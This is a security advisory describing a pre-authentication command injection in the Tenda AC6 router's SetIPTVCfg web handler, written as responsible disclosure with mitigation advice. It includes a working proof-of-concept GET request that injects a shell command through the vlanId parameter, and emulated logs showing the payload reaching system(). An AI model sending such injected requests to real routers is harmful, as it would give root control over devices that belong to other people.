# Tenda AC6 — Pre-Authentication Command Injection in `SetIPTVCfg` (`list` / `vlanId`)

| Field | Value |
|---|---|
| **Product** | Tenda AC6 (AC1200 wireless router) |
| **Firmware** | V15.03.05.16 (`US_AC6V1.0BR_V15.03.05.16_multi_TD01`) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-78 — Improper Neutralization of Special Elements used in an OS Command |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **8.8 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Command injection into `nvram set ... "<value>"` executed by root httpd |
| **Status** | Confirmed at the sink (vendor httpd; `doSystemCmd` intercepted to log format + argument) |
| **CVE ID** | *Submitted — VulDB entry (2026-12-17)* |
| **Disclosure** | Public advisory (this repository) |

> **Fixture note.** Vendor `httpd` under `qemu-arm-static`. `doSystemCmd`
> (`libcommon`, `vsnprintf` then `system()`) is intercepted by a GOT shim that logs
> the format string and its argument; the formatted command is not executed by the
> shim. The log below was captured in the 2026-12-02 run of the AC6 fixture.
>
> **Cross-model note.** Same handler family as CVE22 (AC18); the AC6 build has its own
> GOT addresses and was reproduced separately.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/setiptvcfg_injection.py` | Sends the pre-auth request |
| `evidence/transcript.txt` | Intercepted `doSystemCmd` calls |

---

## 1. Summary

`/goform/SetIPTVCfg/x.jpg` is reachable without a session cookie. `formSetIptv`
reads `stbEn`, `list`, `vlanId` and `iptvType` and calls the IPTV helper, which
builds:

```
nvram set adv.iptv.stballvlans="%s"     (list)
nvram set adv.iptv.stbpvid="%s"         (vlanId)
```

and passes them to `doSystemCmd`, which formats with `vsnprintf` and calls
`system()`. Neither value is validated or escaped.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formSetIptv` (AC6 build) |
| Sink | `doSystemCmd` → `system()` |
| Format strings | `nvram set adv.iptv.stballvlans="%s"`, `nvram set adv.iptv.stbpvid="%s"` |

## 3. Proof of concept

```
GET /goform/SetIPTVCfg/x.jpg?stbEn=1&list=abc&vlanId=";touch /tmp/ac6-iptv;"&iptvType=1
```

Intercepted `doSystemCmd` calls (format | argument), 2026-12-02:

```
nvram set adv.iptv.stballvlans="%s"|abc|
nvram set adv.iptv.stbpvid="%s"|";touch /tmp/ac6-iptv;"|
```

On the real device the formatted string becomes
`nvram set adv.iptv.stbpvid="";touch /tmp/ac6-iptv;""` and `/bin/sh -c` executes the
injected `touch` as root.

## 4. Impact

- Unauthenticated command injection in the root httpd context.
- Read files, change configuration, start/stop services.
- Execution of the formatted command was not performed by the fixture shim.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: validate `list`/`vlanId` (digits/commas only), escape the shell
  quoting, and require authentication for `SetIPTVCfg`.

## 6. Evidence and limitations

- Dynamic: `doSystemCmd` interception shows the attacker string as the `%s` argument.
- The shim logs but does not execute; the `system()` hop is the analysed library
  behaviour, not re-executed.
- Not exercised: physical hardware, WAN-side reachability.

## 7. Timeline

- 2026-12-02 — reproduced at the sink (AC6 fixture).
- 2026-12-17 — advisory published and submitted.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/vendor-01-product-page.png)

*Figure 1 — Tenda AC6 official page.*

![Figure 2](evidence/vendor-02-firmware-v15.03.05.16.png)

*Figure 2 — Tenda AC6 official page.*

![Figure 3](evidence/vendor-03-firmware-detail.png)

*Figure 3 — Tenda AC6 official page.*

